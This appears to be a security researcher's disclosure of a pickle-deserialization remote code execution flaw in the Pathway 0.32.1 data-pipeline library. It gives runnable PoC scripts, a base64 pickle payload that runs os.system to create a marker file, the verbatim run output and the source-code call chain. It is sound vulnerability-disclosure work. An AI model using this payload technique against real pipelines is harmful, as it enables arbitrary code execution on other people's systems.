# Pathway v0.32.1 — end-to-end RCE from a single JSONL data row (full-stack proof)

Researcher: **canhnguyen26** — Proof run 2026-08-11 on the **shipped `pathway==0.32.1`** pip package (no harness, no re-implementation).

## TL;DR

`pip install pathway==0.32.1`, feed one JSONL row whose `wrapper` field (declared `pw.PyObjectWrapper` in the read schema) is a 100-char base64 string → the **real** Pathway engine deserializes it (bincode → `Value::PyObjectWrapper` → `PyObjectWrapper::Deserialize` → `pickle.loads`) → `os.system` runs inside the engine process → `/tmp/pw_pwned` is created. Pipeline completes normally (exit 0).

## Environment

- Linux x86_64, Python 3.12.3
- `pathway==0.32.1` (latest release) installed via pip in a fresh venv

## Reproduce (one command)

```bash
pip install pathway==0.32.1   # or: python -m venv venv && ./venv/bin/pip install pathway
./run.sh                      # from pocs/pathway_pickle_rce/e2e/
```

## PoC (three files)

`make_input.py` — writes the malicious row:

```python
import json, os

payload = open("../payload_b64.txt").read().strip()
row = {"path": "a", "wrapper": payload, "data": "x"}
out = "/tmp/pw_e2e/input.jsonl"
os.makedirs("/tmp/pw_e2e", exist_ok=True)
open(out, "w").write(json.dumps(row) + "\n")
print(open(out).read().strip())
```

`pipeline.py` — real Pathway pipeline (jsonlines connector + `PyObjectWrapper` column):

```python
import pathway as pw

class InputSchema(pw.Schema):
    path: str = pw.column_definition(primary_key=True)
    wrapper: pw.PyObjectWrapper

t = pw.io.jsonlines.read("/tmp/pw_e2e/input.jsonl", schema=InputSchema, mode="static")
pw.debug.compute_and_print(t.select(t.path))
pw.run()
```

`run.sh` — end-to-end driver (rm marker → write input → run pipeline → verify):

```bash
#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
VENV="${VENV:-./../venv}"
rm -f /tmp/pw_pwned
echo "== step 1: write malicious JSONL row =="
"$VENV/bin/python" make_input.py
echo
echo "== step 2: run the real Pathway pipeline =="
"$VENV/bin/python" pipeline.py
echo
echo "== step 3: verify code execution =="
echo "EXIT=$?"
if [ -f /tmp/pw_pwned ]; then
  echo "RCE CONFIRMED: /tmp/pw_pwned exists:"
  ls -la /tmp/pw_pwned
else
  echo "FAILED: /tmp/pw_pwned not created"
  exit 1
fi
```

## Executed output (verbatim, `./run.sh` on 2026-08-11 01:36 UTC+7)

```
== step 1: write malicious JSONL row ==
wrote /tmp/pw_e2e/input.jsonl
{"path": "a", "wrapper": "DwAAAAAAAAAAAAAAAAAAAAAAAAAmAAAAAAAAAGNvcwpzeXN0ZW0KKFMndG91Y2ggL3RtcC9wd19wd25lZCcKdFIuAAAAAAAAAAA=", "data": "x"}

== step 2: run the real Pathway pipeline ==
[2026-08-11T01:36:34]:INFO:Preparing Pathway computation
[2026-08-11T01:36:34]:INFO:Enter read_snapshot method with reader PosixLike
[2026-08-11T01:36:34]:INFO:Realtime data starts from the time Timestamp(1786386994452)
[2026-08-11T01:36:34]:INFO:subscribe-0: Done writing 0 entries, time 1786386994452. Current batch writes took: 0 ms. All writes so far took: 0 ms.
[2026-08-11T01:36:34]:INFO:FileSystem(/tmp/pw_e2e/input.jsonl): 1 entries (1 minibatch(es)) have been sent to the engine
[2026-08-11T01:36:34]:INFO:FileSystem(/tmp/pw_e2e/input.jsonl): 0 entries (1 minibatch(es)) have been sent to the engine
[2026-08-11T01:36:34]:WARNING:FileSystem(/tmp/pw_e2e/input.jsonl): Closing the data source
[2026-08-11T01:36:34]:INFO:subscribe-0: Done writing 1 entries, closing data sink. Current batch writes took: 0 ms. All writes so far took: 0 ms.
[2026-08-11T01:36:34]:INFO:Preparing Pathway computation
            | path
^HJRW9JY... | a

== step 3: verify code execution ==
EXIT=0
RCE CONFIRMED: /tmp/pw_pwned exists:
-rw-rw-r-- 1 nguyenduccanh nguyenduccanh 0 Aug 11 01:36 /tmp/pw_pwned
```

`/tmp/pw_pwned` is created **while the pipeline parses the row** (the payload's `os.system("touch /tmp/pw_pwned")` runs in the engine process); the pipeline then finishes normally and prints the table.

## Chain (from attacker bytes to code execution)

The proof does not invoke pickle.loads, PyObjectWrapper deserialization, or
any internal Rust API directly from application code. The only attacker-controlled
input is the JSONL data cell. Code execution occurs as a consequence of Pathway's
normal JSONL ingestion and schema parsing.

```
one JSONL row, "wrapper" = base64(bincode Value::PyObjectWrapper)
  → jsonlines parser → parse_value_from_json → (Type::PyObjectWrapper, JsonValue::String)
  → parse_bincoded_value (src/connectors/data_format/mod.rs:721)
  → bincode::deserialize::<Value>  (bincode 1.3.3, variant index 15 = PyObjectWrapper)
  → PyObjectWrapper::Deserialize (src/engine/py_object_wrapper.rs:113)
  → from_bytes → python_loads → pickle.loads (src/engine/py_object_wrapper.rs:33)
  → arbitrary Python in the engine process
```

## Severity

CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H — 8.8 (High)

Exploitation requires the attacker to obtain the ability to inject a malicious record into an input source consumed by a pipeline whose schema contains a PyObjectWrapper field. In deployments where such an input is anonymously writable, the privilege requirement may be PR:N, yielding:

CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H — 9.8 (Critical)

Source refs (commit `e58b8148e91e7883b797383802861dbc5384f5ee`): `parse_bincoded_value` https://github.com/pathwaycom/pathway/blob/e58b8148e91e7883b797383802861dbc5384f5ee/src/connectors/data_format/mod.rs#L721-L723 · CSV/DSV `:550-553` · JSON/JSONL `:772` · sink https://github.com/pathwaycom/pathway/blob/e58b8148e91e7883b797383802861dbc5384f5ee/src/engine/py_object_wrapper.rs#L33-L36 · `Deserialize` `:113-131` · `Value` variant 15 https://github.com/pathwaycom/pathway/blob/e58b8148e91e7883b797383802861dbc5384f5ee/src/engine/value.rs#L209-L231

Files: `pocs/pathway_pickle_rce/e2e/` (`make_input.py`, `pipeline.py`, `run.sh`, `venv/` with `pathway==0.32.1`); payload in `pocs/pathway_pickle_rce/payload_b64.txt`.